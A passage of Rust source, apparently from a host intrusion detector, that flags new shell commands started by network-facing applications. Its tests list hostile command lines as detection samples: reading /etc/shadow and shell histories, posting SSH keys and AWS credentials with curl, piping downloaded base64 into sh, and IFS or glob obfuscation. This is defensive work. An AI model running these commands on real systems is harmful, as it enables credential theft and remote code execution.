    out.retain(|(s, _)| once.insert(s.name));
    out
}

/// The same for a program that was started without a shell. Of what it was
/// given only the whole is known, with spaces between: what looks like several
/// words can be one, and a visitor may have typed it.
fn signs_alone(program: &str, args: &[&str]) -> Vec<(Sign, String)> {
    // Up to the first that can be text, and that one.
    let plain = |a: &&&str| {
        let short = a.len() < 2 || a.bytes().all(|b| b.is_ascii_digit());
        let text = ["name", "path", "regex"].iter().any(|o| a.ends_with(o));
        short || WIDE.contains(*a) || a.starts_with('-') && !text
    };
    let certain = match matches!(program, "curl" | "wget") || PATTERN_FIRST.contains(&program) {
        true => 0,
        false => args.iter().take_while(plain).count() + 1,
    };
    let of = |args: &[&str]| {
        let words = [&[program], args].concat();
        sign_of(&words, &words)
    };
    let found = of(args).and_then(|(s, what)| {
        let args = &args[..certain.min(args.len())];
        let sure = !args.iter().any(|a| a.contains(['<', '>'])) && of(args).map(|f| f.0) == Some(s);
        let why = "words that it is given look like what an intruder runs, but a visitor may have typed them";
        let text = sign("in_text", Says::Little, why)?;
        Some((if sure { s } else { text }, what))
    });
    let cmd = Cmd::of([&[program], args].concat());
    let temp = commands::odd("", &[cmd]).contains(&IN_TEMP);
    let temp = sign("temp", Says::Works, IN_TEMP).filter(|_| temp);
    found
        .into_iter()
        .chain(temp.map(|s| (s, program.to_string())))
        .collect()
}

// --------------------------------------------------- the form of a command

/// These are parts of a shell line rather than programs.
const GLUE: &[&str] = &[
    "cd", "echo", "printf", "export", "set", "unset", "local", "true", "false", ":", "test", "[",
    "[[", "exit", "return", "read", "wait", "trap", "umask", "ulimit", "sleep", "fi", "done",
    "esac", "for", "case", "shift", "{", "}", "break", "continue", "in",
];
/// Many tools in one: the first word they are given counts as well.
const MANY: &[&str] = &[
    "git",
    "systemctl",
    "service",
    "docker",
    "podman",
    "kubectl",
    "npm",
    "npx",
    "yarn",
    "pip",
    "apt",
    "apt-get",
    "dnf",
    "yum",
    "ip",
    "openssl",
    "aws",
    "gcloud",
    "nmcli",
];
const TO_A_HOST: &[&str] = &["curl", "wget", "nc", "ncat", "ssh", "scp", "rsync"];
const KEY: usize = 120;

/// A path as it is the next time: without dates, numbers and the names that
/// jobs get at random.
fn steady(path: &str) -> String {
    if in_temp(path) {
        return format!("/{}/...", path.split('/').nth(1).unwrap_or("tmp"));
    }
    let random = |c: &str| {
        let b = c.as_bytes();
        let turns = b.windows(2);
        turns
            .filter(|p| p[0].is_ascii_digit() && p[1].is_ascii_alphabetic())
            .count()
            > 1
    };
    let parts = path.split('/').map(|c| if random(c) { "#" } else { c });
    same_program(&parts.collect::<Vec<_>>().join("/"))
}

/// What one command is remembered by: the program, and as much of what it is
/// told as makes it another one.
fn form(words: &[&str]) -> Option<String> {
    let (words, _) = without_redirections(words);
    let cmd = Cmd::of(words);
    let (p, args) = cmd.program()?;
    let first = cmd
        .words
        .iter()
        .find(|w| !assigns(w))
        .copied()
        .unwrap_or("");
    let as_root = matches!(base(first), "sudo" | "doas");
    let name = norm_name(base(p));
    if GLUE.contains(&name.as_str()) || !name.contains(|c: char| c.is_alphanumeric()) {
        return None;
    }
    let short = match p.contains('/') && !shells::system_path(p) {
        true => steady(p),
        // (python3.12, ffmpeg-7.1; but base64 is called that.)
        false if code::interpreter(&name) => name
            .trim_end_matches(|c: char| c.is_ascii_digit() || c == '.')
            .to_string(),
        false if name.contains(['-', '.']) => without_numbers(&name),
        false => name.clone(),
    };
    let args: Vec<&str> = args.to_vec();
    let given = match procs::is_shell(&name) {
        true => Some(code::shell(&args)),
        false => code::given(&name, &args).map(|(g, _)| g),
    };
    let more = match given {
        Some(Given::Script(s) | Given::Module(s)) => steady(s),
        Some(Given::Code(o)) => {
            let at = args.iter().position(|a| a.starts_with(o));
            let code = at.and_then(|i| args.get(i + 1)).copied().unwrap_or("");
            format!("-c {}", clip(&without_numbers(code), 60))
        }
        Some(_) => String::new(),
        None if MANY.contains(&name.as_str()) => {
            let plain = |a: &&&str| {
                a.starts_with(|c: char| c.is_ascii_lowercase())
                    && a.bytes().all(|b| b.is_ascii_lowercase() || b == b'-')
            };
            args.iter()
                .find(plain)
                .map(|a| a.to_string())
                .unwrap_or_default()
        }
        None if TO_A_HOST.contains(&name.as_str()) => {
            let to = args
                .iter()
                .find(|a| a.contains("://") || sends::like_a_host(a));
            to.map(|a| clip(&sends::host(a), 60)).unwrap_or_default()
        }
        None => String::new(),
    };
    let sudo = if as_root { "sudo " } else { "" };
    Some(clip(format!("{}{} {}", sudo, short, more).trim_end(), KEY))
}

/// The commands of a line in that form, those of a shell in it as well.
fn forms(simple: &[Simple]) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    let mut glue = None;
    for c in simple {
        let words: Vec<&str> = c.words.iter().map(|w| w.text.as_str()).collect();
        let found = match inner(&words) {
            Some(line) => forms_once(&line),
            None => form(&words).into_iter().collect(),
        };
        if found.is_empty() {
            glue = glue.or_else(|| words.first().map(|w| clip(w, 40)));
        }
        out.extend(found);
    }
    if out.is_empty() {
        out.extend(glue);
    }
    let mut once = HashSet::new();
    out.retain(|e| once.insert(e.clone()));
    out
}

fn forms_once(line: &str) -> Vec<String> {
    let of = |c: Simple| {
        let words: Vec<&str> = c.words.iter().map(|w| w.text.as_str()).collect();
        form(&words)
    };
    split(line).into_iter().filter_map(of).collect()
}

// ------------------------------------------------------------------ judged

const NOT_READ: &str = "(not read)";

/// What a shell was given.
#[derive(Debug, PartialEq)]
enum Task {
    Line(String),
    Script(String),
    /// Nothing: whatever comes in, or is typed.
    Prompt,
    /// `bash --version`
    Nothing,
    /// It was gone before it could be read, but it ran these.
    Ran(Vec<String>),
    Unread,
}

fn task_of(p: &ProcInfo) -> Task {
    let of = |args: &[&str]| match code::shell(args) {
        Given::Script(s) => Task::Script(s.to_string()),
        Given::Code(_) => {
            let line = line::exact(args).map(str::to_string);
            line.map_or(Task::Unread, Task::Line)
        }
        Given::Nothing => Task::Nothing,
        _ => Task::Prompt,
    };
    if let Some(s) = p.shell.as_deref() {
        match s.ended_after.as_str() {
            "" => {}
            shells::NOT_TOLD | shells::NO_PROGRAM | shells::NO_MAILER => return Task::Unread,
            ran => {
                let its_own = ran.lines().filter(|l| !l.ends_with(shells::PERHAPS));
                let ran: Vec<String> = its_own.take(10).map(str::to_string).collect();
                return match ran.is_empty() {
                    true => Task::Unread,
                    false => Task::Ran(ran),
                };
            }
        }
        if procs::is_shell(&norm_name(&s.name)) && s.argv.len() > 1 {
            let args: Vec<&str> = s.argv[1..].iter().map(String::as_str).collect();
            return of(&args);
        }
        if let Some(line) = shells::turned_into(s).filter(|_| !procs::is_shell(&s.name)) {
            return Task::Line(line);
        }
    }
    // (What follows the command is in here too. A line that uses it was given
    // some, and that can be what a visitor typed.)
    let more = ["$0", "$1", "$@", "$*", "${1", "${@"];
    let line = shells::given(&p.cmdline).filter(|l| !more.iter().any(|m| l.contains(m)));
    if let Some(line) = line {
        return Task::Line(line.to_string());
    }
    let words: Vec<&str> = p.cmdline.split_whitespace().collect();
    match words.split_first() {
        Some((sh, args)) if procs::is_shell(norm_name(base(sh)).trim_start_matches('-')) => {
            // (Without quotes nobody knows where the command ends.)
            match of(args) {
                Task::Line(_) => Task::Unread,
                t => t,
            }
        }
        _ => Task::Unread,
    }
}

/// What an application did in this pass, each thing once: it can start
/// thousands of shells between two passes.
struct New<'a> {
    app: Arc<App>,
    service: &'a ProcInfo,
    signs: Vec<(Sign, String, &'a ProcInfo, String)>,
    /// How it is remembered, what it was, and what the shell was given.
    ran: Vec<(String, &'a ProcInfo, String)>,
}

/// More is not remembered of one application either.
const MOST_NEW: usize = 100;

impl<'a> New<'a> {
    fn signs(&mut self, found: Vec<(Sign, String)>, p: &'a ProcInfo, command: &str) {
        for (s, what) in found {
            if !self.signs.iter().any(|(k, ..)| k.name == s.name) {
                self.signs.push((s, what, p, command.to_string()));
            }
        }
    }

    fn ran(&mut self, keys: Vec<String>, p: &'a ProcInfo, command: &str) {
        for key in keys {
            if self.ran.len() < MOST_NEW && !self.ran.iter().any(|(k, ..)| *k == key) {
                self.ran.push((key, p, command.to_string()));
            }
        }
    }
}

/// How many processes without a known answer are asked in a pass whether they
/// take connections.
struct Budget<'a> {
    left: u32,
    of: HashMap<&'a str, u32>,
}

impl<'a> Budget<'a> {
    fn take(&mut self, user: &'a str) -> bool {
        let own = self.of.entry(user).or_default();
        if self.left == 0 || *own >= 4 {
            return false;
        }
        *own += 1;
        self.left -= 1;
        true
    }
}

impl Apps {
    /// Judge what has started since the last pass.
    pub fn judge<'a>(
        &mut self,
        cfg: &Config,
        started: impl Iterator<Item = &'a Captured>,
        memory: &mut Memory,
        host: &Host,
        now: u64,
        at: Instant,
    ) -> Vec<Finding> {
        let mut new: BTreeMap<String, New> = BTreeMap::new();
        let mut budget = Budget {
            left: 8,
            of: HashMap::new(),
        };
        for c in started {
            let Some((app, i, nested)) = self.above(cfg, c, memory, host, now, &mut budget) else {
                continue;
            };
            let service = &c.ancestors[i];
            // (It is one of those by now: proc.service_shell has it.)
            if procs::is_service(service, cfg).is_some() {
                continue;
            }
            let n = new.entry(app.id.clone()).or_insert_with(|| New {
                app,
                service,
                signs: Vec::new(),
                ran: Vec::new(),
            });
            one_start(cfg, c, service, i == 0, nested, n);
        }
        let day = now / 86_400;
        let mut out = Vec::new();
        for (id, mut n) in new {
            let Memory { apps, daily, .. } = &mut *memory;
            let known_for = apps.days(&id, now);
            let learns = now < CLOCK_SANE || known_for < LEARN;
            // (`tell_if` without room: asked, and not noted yet.)
            let mut is_new = |key: &str| {
                let mut new = false;
                apps.ran.tell_if(&id, key, day, || {
                    new = true;
                    false
                });
                new
            };
            n.signs.retain(|(s, ..)| is_new(&format!("!{}", s.name)));
            n.ran.retain(|(key, ..)| is_new(key));
            n.ran.retain(|(key, ..)| {
                let tool = key.split(' ').next().unwrap_or("");
                // It fetches from one more of many addresses. (Not noted: that
                // would push out what else it runs.)
                let any = TO_A_HOST.contains(&tool)
                    && key.contains(' ')
                    && apps.ran.known(&id, &format!("{} ", tool)) >= ADDRESSES;
                if learns && !any {
                    apps.ran.tell(&id, key, day);
                }
                !learns && !any
            });
            if n.signs.is_empty() && n.ran.is_empty() {
                continue;
            }
            self.hints
                .retain(|h| at.saturating_duration_since(h.at) <= TOGETHER);
            let small = |s: &Sign| matches!(s.says, Says::Looks | Says::Works);
            for (sign, what, ..) in n.signs.iter().filter(|(s, ..)| !learns && small(s)) {
                // (Each once, so that no application takes the room of others.)
                self.hints
                    .retain(|h| h.app != id || h.sign.name != sign.name);
                self.hints.push(Hint {
                    app: id.clone(),
                    sign: *sign,
                    what: what.clone(),
                    at,
                });
            }
            let hints: Vec<&Hint> = self.hints.iter().filter(|h| h.app == id).collect();
            let looks = hints.iter().find(|h| h.sign.says == Says::Looks);
            let pair = looks.and_then(|a| {
                let b = hints.iter().find(|b| b.sign.name != a.sign.name)?;
                Some(format!("{} and {}", a.what, b.what))
            });
            let pair = pair.filter(|_| n.signs.iter().any(|(s, ..)| small(s)));
            let enough = n.signs.iter().any(|(s, ..)| s.says == Says::Enough) || pair.is_some();
            let severity = match enough && !learns {
                true => Severity::High,
                false => Severity::Medium,
            };
            let most = if severity == Severity::High {
                10
            } else {
                A_DAY
            };
            if !daily.room_of(most, RULE, severity, &id, day) {
                continue;
            }
            for (s, ..) in &n.signs {
                apps.ran.tell(&id, &format!("!{}", s.name), day);
            }
            for (key, ..) in &n.ran {
                apps.ran.tell(&id, key, day);
            }
            out.extend(finding(n, severity, pair, learns, known_for));
        }
        out
    }

    /// The application above a start, how far above, and whether a shell or a
    /// build stands between: what those start is their business.
    fn above<'a>(
        &mut self,
        cfg: &Config,
        c: &'a Captured,
        memory: &mut Memory,
        host: &Host,
        now: u64,
        budget: &mut Budget<'a>,
    ) -> Option<(Arc<App>, usize, bool)> {
        let mut nested = false;
        for (i, a) in c.ancestors.iter().enumerate() {
            if a.pid == c.p.pid {
                return None;
            }
            let id = (a.pid, a.start);
            let mut app = self.seen.get(&id).cloned().flatten();
            // It can be younger than the last look.
            let known = procs::is_shell(&starts::name_of(a)) || starts::launches(a);
            let system = distributed(a) && !runtime(a);
            let worth = a.exe.starts_with('/') && !known && !system;
            if !self.seen.contains_key(&id) && worth && budget.take(&a.user) {
                let ports = || (host.listens)(a.pid);
                app = self.ask(cfg, &mut memory.apps, a, &ports, host, now);
            }
            if let Some(app) = app {
                return Some((app, i, nested));
            }
            let name = starts::name_of(a);
            let own = procs::is_shell(&name) || procs::is_shell(&norm_name(&a.name));
            let builds = own || fresh::builds(a);
            nested |= builds;
            let same = c.ancestors.get(i + 1);
            let same = same.is_some_and(|b| procs::same_file(&a.exe, &b.exe));
            if !(builds || same || starts::launches(a) || code::interpreter(&name)) {
                return None;
            }
        }
        None
    }
}

/// Note what of this start may be new.
fn one_start<'a>(
    cfg: &Config,
    c: &'a Captured,
    service: &ProcInfo,
    direct: bool,
    nested: bool,
    new: &mut New<'a>,
) {
    let real = starts::behind_loader(&c.p);
    let p = real.as_ref().unwrap_or(&c.p);
    if procs::allowed(p, cfg) || procs::allowed(&c.p, cfg) {
        return;
    }
    let name = starts::name_of(p);
    let shell = [&name, &norm_name(&p.name)]
        .into_iter()
        .any(|n| procs::is_shell(n));
    if !shell {
        // (proc.suspicious_path has what lies in a temp directory. Arguments
        // that were not read say nothing.)
        if p.cmdline.is_empty() || in_temp(&p.exe) {
            return;
        }
        let args = starts::arguments(p).join(" ").to_ascii_lowercase();
        let args: Vec<&str> = args.split_whitespace().collect();
        new.signs(signs_alone(&starts::called(p), &args), &c.p, &p.cmdline);
        return;
    }
    // A shell forks before it runs a command.
    let copy = c.ancestors.first().is_some_and(|a| {
        !p.cmdline.is_empty() && (&a.name, &a.exe, &a.cmdline) == (&p.name, &p.exe, &p.cmdline)
    });
    let told = norm_name(&p.name);
    if copy
        || procs::reverse_shell(&told, &line::of_process(p)).is_some()
        || procs::lolbin(&told, &line::of_process(p)).is_some()
    {
        return;
    }
    let names = procs::listed_as(service);
    let command = shells::command_of(p);
    let allows = |n: &String| match &command {
        Ok(c) => shells::allowed(c, n, direct, cfg).is_some(),
        Err(_) => shells::unread_but_likely_known(p, n, direct, cfg),
    };
    if names.iter().any(allows) {
        return;
    }
    let mut ran: Vec<String> = Vec::new();
    let line = match task_of(p) {
        Task::Line(line) => {
            let simple = split(&line);
            new.signs(signs(&line, &simple), &c.p, &line);
            ran.extend(forms(&simple));
            line
        }
        Task::Script(s) => {
            if in_temp(&s) {
                let s = sign("temp", Says::Works, IN_TEMP).map(|s| (s, "sh".into()));
                new.signs(s.into_iter().collect(), &c.p, &p.cmdline);
            }
            // (In a system directory it is a program like others.)
            if !shells::system_path(&s) {
                ran.push(clip(&format!("sh {}", steady(&s)), KEY));
            }
            p.cmdline.clone()
        }
        Task::Nothing => return,
        // (`... | sh` in a line: what that starts is looked at by itself.)
        Task::Prompt if nested && c.pipe.is_some() => return,
        Task::Prompt => {
            let s = sign("prompt", Says::Enough, PROMPT).map(|s| (s, String::new()));
            new.signs(s.into_iter().collect(), &c.p, &p.cmdline);
            p.cmdline.clone()
        }
        Task::Ran(all) => {
            let name = |f: &String| clip(&without_numbers(&norm_name(basename(f))), KEY);
            ran.extend(all.iter().map(name));
            all.join(", ")
        }
        Task::Unread => {
            ran.push(NOT_READ.into());
            String::new()
        }
    };
    if let Some(s) = p.shell.as_deref().filter(|s| !s.env.is_empty()) {
        let mut names = s.env.clone();
        names.sort();
        ran.push(clip(&format!("with {}", names.join(", ")), KEY));
    }
    if !nested {
        new.ran(ran, &c.p, &line);
    }
}

// ----------------------------------------------------------------- the finding

/// `node (server.js)`
fn called(a: &ProcInfo) -> String {
    let words: Vec<&str> = a.cmdline.split_whitespace().skip(1).collect();
    let names = procs::listed_as(a);
    // (Node.js calls itself "MainThread".)
    let name = match norm_name(&a.name) == names[0] {
        true => a.name.clone(),
        false => names[0].clone(),
    };
    let script = match code::given(&starts::name_of(a), &words) {
        Some((Given::Script(s) | Given::Module(s), _)) => basename(s),
        _ => "",
    };
    let known = script.is_empty() || name.contains(script) || script.starts_with('(');
    clip(
        &if known {
            name
        } else {
            format!("{} ({})", name, script)
        },
        60,
    )
}

fn days(n: u64) -> String {
    match n {
        0 => "less than a day".into(),
        1 => "1 day".into(),
        n => format!("{} days", n),
    }
}

fn sentence(why: &str) -> String {
    let mut c = why.chars();
    let first = c.next().map(|f| f.to_ascii_uppercase());
    first.into_iter().chain(c).collect()
}

fn finding(
    n: New,
    severity: Severity,
    pair: Option<String>,
    learns: bool,
    known_for: u64,
) -> Option<Finding> {
    let service = n.service;
    let name = called(service);
    // The one that says the most.
    let sign = n.signs.iter().min_by_key(|(s, ..)| match s.says {
        Says::Enough => 0,
        Says::Looks => 1,
        Says::Works => 2,
        Says::Little => 3,
    });
    let (p, command) = match sign {
        Some((_, _, p, command)) => (*p, command),
        None => n.ran.first().map(|(_, p, command)| (*p, command))?,
    };
    // Never more than the form of it: only the evidence has its passwords
    // taken out.
    let form = |(key, ..): &(String, _, _)| match key.split_once(" -c ") {
        Some((program, _)) => format!("{} -c", program),
        None => key.clone(),
    };
    let ran = clip(&n.ran.iter().map(form).collect::<Vec<_>>().join(", "), 80);
    let unread = n.ran.iter().all(|(key, ..)| key == NOT_READ);
    let did = match sign {
        Some((s, ..)) if s.name == "prompt" => "started a shell without a command".into(),
        Some((s, what, ..)) if s.says == Says::Enough || pair.is_some() => {
            let both = pair.filter(|_| s.says != Says::Enough);
            let what = both.unwrap_or_else(|| what.clone());
            format!("did what an intruder does first: {}", clip(&what, 80))
        }
        Some((_, what, ..)) => format!("ran a command it has not run before: {}", clip(what, 80)),
        None if unread => "started a shell, and its command could not be read".into(),
        None if n.ran.len() == 1 => format!("ran a command it has not run before: {}", ran),
        None => {
            let more = if n.ran.len() < MOST_NEW {
                ""
            } else {
                " or more"
            };
            let n = n.ran.len();
            format!("ran {}{} commands it has not run before: {}", n, more, ran)
        }
    };
    let title = format!("{} {} (pid {})", name, did, p.pid);
    let mut detail = format!(
        "The application '{}' (pid {}) takes connections itself ({}). ",
        name, service.pid, n.app.listens_on
    );
    let since = days(known_for);
    if n.signs.is_empty() {
        let what = match unread {
            true => "that had ended before its command could be read",
            false => &format!("for {}", ran),
        };
        detail.push_str(&format!("It has now started a shell {}, which it had not done in the {} that Tripvex has watched it. Applications run other programs for good reasons, often since an update, so this is reported once. An intruder who can run code inside the application does the same.", what, since));
    } else {
        for (s, ..) in &n.signs {
            detail.push_str(&format!("{}. ", sentence(s.why)));
        }
        detail.push_str(&format!("It had not done that in the {} that Tripvex has watched it. Few applications need this; somebody who has just found a way to run commands through one nearly always does it.", since));
    }
    if learns {
        detail.push_str(" This is rated medium, not high: Tripvex has watched the application for less than 7 days so far, and this may be its normal work.");
    }
    let key = sign.map_or_else(|| n.ran[0].0.clone(), |(s, ..)| format!("!{}", s.name));
    let home = match &n.app.home {
        Home::Unit(u) => u.clone(),
        Home::Container(id) => format!("container {}", id.chars().take(12).collect::<String>()),
        Home::System(guest) => guest.clone(),
    };
    let commands: Vec<String> = {
        let all = n
            .signs
            .iter()
            .map(|(.., c)| c)
            .chain(n.ran.iter().map(|(.., c)| c));
        let mut once = HashSet::from([command.as_str()]);
        let more = all.filter(|c| !c.is_empty() && once.insert(c.as_str()));
        more.take(10)
            .map(|c| clip(&c.replace('\n', " "), 200))
            .collect()
    };
    let signs: Vec<&str> = n.signs.iter().map(|(s, ..)| s.name).collect();
    let mut f = procs::base(RULE, severity, title, p)
        .key(clip(&format!("{}|{}|{}", n.app.id, key, severity), 300))
        .detail(detail)
        .ev("service", &service.name)
        .ev("service_pid", service.pid)
        .ev("service_exe", &service.exe)
        .ev("service_cmdline", clip(&service.cmdline, 300))
        .ev("app", home)
        .ev("listens_on", &n.app.listens_on)
        .ev("command", clip(command, 1000))
        .ev("commands", commands.join("\n"))
        .ev("signs", signs.join(", "))
        .ev("known_for", since);
    f.next_steps = crate::detect::playbook::steps(RULE)
        .iter()
        .map(|s| s.to_string())
        .collect();
    let entry = shells::command_of(p).ok().and_then(|c| {
        let name = procs::listed_as(service).swap_remove(0);
        // (Not one with a password in it: this goes to the server.)
        let entry = shells::entry_for(&name, &c).filter(|_| super::shown(&c) == c);
        entry.filter(|e| e.len() <= 1000)
    });
    if let Some(e) = entry {
        f = f.ev("allow_entry", &e);
        f.next_steps.push("Only if you know that the application runs exactly this command and it is reported again: add the text of `allow_entry` in the evidence to agent.toml and restart the agent.".into());
    }
    Some(f)
}

#[cfg(test)]
mod tests {
    use super::super::told::AGAIN_DAYS;
    use super::*;
    use crate::detect::extended::anything;
    use crate::detect::extended::starts::tests::p;
    use crate::detect::line::MOST_COMMANDS;
    use tripvex_common::ShellStart;

    const DAY: u64 = 86_400;
    const NOW: u64 = 1_800_000_000;

    fn signs_of(line: &str) -> Vec<(&'static str, Says)> {
        let found = signs(line, &split(line)).into_iter();
        found.map(|(s, _)| (s.name, s.says)).collect()
    }

    /// What applications really run.
    const QUIET: &str = r##"
convert /tmp/in.png /srv/out.png
TMPDIR=/tmp/work ffmpeg -i rtmp://example.com/live/a -c copy /srv/hls/a.m3u8
ffmpeg -i "concat:/tmp/a.ts|/tmp/b.ts" -c copy /srv/out.mp4
ffmpeg -i a -filter_complex "[0:v]scale=1280:720,setsar=1[v];[1:a]anull[a]" out.mp4
ffmpeg -i 'https://example.com/a?b=1&c=2' -vf "drawtext=text='a;b':x=1" -f hls /srv/x.m3u8 2>&1
curl -s -d '{"a":1,"b":2}' https://example.com/hook
curl -s -o /tmp/list.json https://example.com/list.json && jq '.a | .b' /tmp/list.json
curl --key /home/app/.ssh/id_x https://example.com/
yt-dlp -o "/tmp/%(id)s.%(ext)s" "https://example.com/watch?v=x&t=1"
df -h | grep /dev/sda
who; echo "---"; w
id -u app
id -un
getent passwd 0,1000
export LC_ALL=C; lscpu; unset LC_ALL
cat /proc/mounts 2>/dev/null
cat /proc/cpuinfo | grep Serial
find /srv/cache -mtime +7 -exec rm {} \;
find /srv/cache -type f -name '*.ts' -mmin +60 -delete
find /srv/hls -type f ! -perm 644 -exec chmod 644 {} +
find /var/www -type d ! -perm 755
find /srv/shared -type d ! -perm 2775 -exec chmod 2775 {} +
ssh -i /home/app/.ssh/id_ed25519 deploy@example.com uptime
ansible-playbook --private-key ~/.ssh/id_ed25519 site.yml
rclone --sftp-key-file /home/app/.ssh/id_rsa sync a: b:
GIT_SSH_COMMAND="ssh -i /home/app/.ssh/id_x" git fetch origin
sudo systemctl restart nginx
sudo -n reboot
su postgres -c "pg_dump app"
su - postgres --command "pg_dump app"
old=$IFS; IFS=,; set -- $LIST; IFS=$old
case "$1" in a*) echo a;; b?) echo b;; esac
for f in /srv/in/*.mp4; do ffprobe "$f"; done
"$FFMPEG" -i x y
/usr/bin/node /srv/app/a.js --x={a,b}
/usr/lib/postgresql/*/bin/pg_dump app
/opt/jdk*/bin/java -version
env NODE_ENV=production node a.js
tar czf /tmp/b.tgz -C /srv data
systemctl --all --type=service --no-legend 2> /dev/null
awk '{print $1,$2}' /proc/loadavg
mysqldump app | gzip > /tmp/x.sql.gz
mysqldump app order_history
grep app /etc/passwd
grep -r '/etc/shadow' /srv/docs
grep '/dev/tcp/' /srv/docs/bash.txt
echo '/etc/shadow'
curl -s 'https://example.com/?q=/etc/shadow'
curl https://example.com/.bash_history
cat /data/watch_history.json
sqlite3 app.db "select count(*) from play_history"
psql -c "delete from job_history where day < 7"
rm -f viewer_history.csv
chmod +x /srv/app/run.sh && /srv/app/run.sh
openssl enc -aes-256-cbc -d -in /srv/a.enc -out /srv/a
curl -s https://example.com/a.json | python3 -m json.tool
echo "it's $(date +%F)" >> /srv/log; ls "$(dirname "$0")"
x=$(curl -s https://example.com/v); echo "$x"
curl -fsS https://example.com/health || exit 1
wget -q https://example.com/geo.mmdb -O /srv/geo.mmdb && mv /srv/geo.mmdb /srv/data/
while ! nc -z 192.0.2.1 5432; do sleep 1; done
mkfifo /srv/hls/cam.fifo
mkfifo /srv/a.pipe; ffmpeg -i rtmp://example.com/a -f mpegts - > /srv/a.pipe & cat /srv/a.pipe | ffmpeg -i - b.ts
/usr/lib/jvm/java-*-openjdk-amd64/bin/java -version
/usr/pgsql-1[0-9]/bin/pg_dump app
/usr/pgsql-[0-9]*/bin/pg_dump app
case "$f" in /srv/a*) echo x;; /srv/b*) echo y;; esac
python3 -c 'import socket; print(socket.gethostname())'
python3 -c "import socket; s=socket.create_connection(('db',5432))"
python3 /srv/app/ask.py -c 'socket and process'
sudo -i -u postgres pg_dump app
sudo -s systemctl restart x
sudo -n true
su - tomcat /opt/tomcat/bin/startup.sh
su -s /bin/sh app /srv/app/x.sh
su app --session-command 'x'
cat ~/.ssh/id_ed25519.pub
grep -q app /etc/sudoers
getcap /usr/bin/ping
capsh --has-p=cap_net_admin
curl -d 'text=/etc/shadow' https://example.com/hook
curl -d /etc/shadow https://example.com/hook
curl -d 'mail me@/etc/shadow' https://example.com/hook
curl -E ~/.ssh/id_x https://example.com
wget --post-data=/etc/shadow https://example.com/hook
sh < /srv/app/x.sh
bash --version
until (echo > /dev/tcp/db/5432) 2>/dev/null; do sleep 1; done; echo up
until (echo > /dev/tcp/127.0.0.1/6379) >/dev/null 2>&1; do sleep 1; done; exec node /srv/app/a.js
timeout 1 bash -c '</dev/tcp/127.0.0.1/1935' && echo rtmp up
timeout 1 bash -c 'cat < /dev/null > /dev/tcp/db/5432'
timeout 1 bash -c 'exec 3<>/dev/tcp/db/5432'
bash -c "</dev/tcp/$DB_HOST/5432" && echo ok
(exec 3<>/dev/tcp/db/5432) && echo up
exec 3<>/dev/tcp/127.0.0.1/9000; echo 'GET /up' >&3; grep -q ok <&3
grep '>/dev/tcp/' /srv/docs/bash.txt
find / -xdev -name 'ffmpeg*' -type f -perm /111
find /usr -perm -u+x -name 'chrom*'
grep -rln -- '/etc/shadow' /srv/shop
grep -r -n '/root/.ssh/id_rsa' /srv/shop
grep -rn -m 20 '/proc/self/environ' /srv/shop
grep -rni --include=*.md '/root/.bash_history' /srv/shop
grep -A 2 -B 2 '/etc/shadow' /srv/shop/a.md
grep -E -n '/etc/shadow' /srv/shop/a.md
rg --json -n '/etc/shadow' /srv/shop
awk -F : -v q='/etc/shadow' '$1 == q' /srv/shop/a
"##;

    #[test]
    fn what_applications_run_shows_nothing() {
        for l in QUIET.lines().filter(|l| !l.is_empty()) {
            assert_eq!(signs_of(l), [], "{}", l);
        }
        // Not enough for more than medium, together with any other of these.
        for (l, name, says) in [
            ("curl -L https://example.com/yt-dlp -o /usr/local/bin/yt-dlp && chmod a+rx /usr/local/bin/yt-dlp", "download", Says::Works),
            ("python3 /tmp/tmpab12/job.py", "temp", Says::Works),
            ("curl -Lo /tmp/yt-dlp https://example.com/yt-dlp && chmod +x /tmp/yt-dlp && mv /tmp/yt-dlp /usr/local/bin/", "download", Says::Works),
            ("curl -o /srv/bin/x https://example.com/x && chmod +x /srv/bin/x && /srv/bin/x --version", "download", Says::Works),
            ("node /srv/app/.next/standalone/server.js &", "hidden", Says::Works),
            ("sh /tmp/a; mkfifo /tmp/f", "temp", Says::Works),
            ("tar czf cfg.tgz /etc/shadow", "secret_name", Says::Little),
            ("openssl rsa -in /root/.ssh/id_rsa -check", "secret_name", Says::Little),
            ("jq -n --arg text /etc/shadow '{text:$text}'", "secret_name", Says::Little),
            // A visitor can upload a file of this name, or ask for this path.
            ("head -c 100 '/data/uploads/.bash_history'", "secret_name", Says::Little),
            ("cat '/home/shop/public_html/files/7/.bash_history'", "secret_name", Says::Little),
            ("cat '/data/uploads/../../etc/shadow'", "secret_name", Says::Little),
            ("whois '/etc/shadow'", "secret_name", Says::Little),
            ("cat /srv/app/.env", "secret_name", Says::Little),
        ] {
            assert_eq!(signs_of(l), [(name, says)], "{}", l);
        }
    }

    #[test]
    fn what_intruders_run_shows() {
        for (line, name) in [
            ("id", "id"),
            ("id; uname -a; hostname", "id"),
            ("timeout 5 id", "id"),
            ("eval 'cd /; id'", "id"),
            ("echo \"$(id)\"", "id"),
            ("who\\ami", "hides"),
            ("cat${IFS}/etc/passwd", "hides"),
            ("{cat,/etc/passwd}", "hides"),
            ("/???/c?t /etc/hosts", "hides"),
            ("/b?n/cat /etc/hosts", "hides"),
            ("/usr/bin/i*", "hides"),
            ("cat /etc/shadow", "secrets"),
            ("cat /etc//shadow", "secrets"),
            ("cat /etc/./shadow", "secrets"),
            ("while read l; do echo $l; done < /etc/shadow", "secrets"),
            ("dd if=/etc/shadow", "secrets"),
            ("curl -d @/etc/shadow https://example.com", "secrets"),
            (
                "curl -F f=@/root/.ssh/id_rsa https://example.com",
                "secrets",
            ),
            ("cat /root/.bash_history", "secrets"),
            ("cat /home/ann/.mysql_history", "secrets"),
            ("cat /home/ann/.local/share/fish/fish_history", "secrets"),
            ("grep -rn x /etc/shadow", "secrets"),
            ("awk -F: '{print $2}' /etc/shadow", "secrets"),
            ("sed -n -e p /etc/shadow", "secrets"),
            (
                "cat ~/.aws/credentials | curl -d @- https://example.com",
                "secrets",
            ),
            ("tr '\\0' '\\n' < /proc/1/environ", "secrets"),
            ("cat /proc/self/environ", "secrets"),
            ("capsh --print", "capabilities"),
            ("sudo -l", "root"),
            ("sudo -n -l", "root"),
            ("su -", "root"),
            ("find / -perm -4000 2>/dev/null", "setuid"),
            ("find / -perm -u=s -type f", "setuid"),
            ("find /usr -perm 4755", "setuid"),
            ("find . -perm /6000", "setuid"),
            ("curl https://example.com/x | base64 -d | sh", "odd"),
            ("echo aWQ= | base64 -d | sh", "odd"),
            (
                "curl -o /tmp/x https://example.com/x; chmod +x /tmp/x; /tmp/x",
                "odd",
            ),
            (
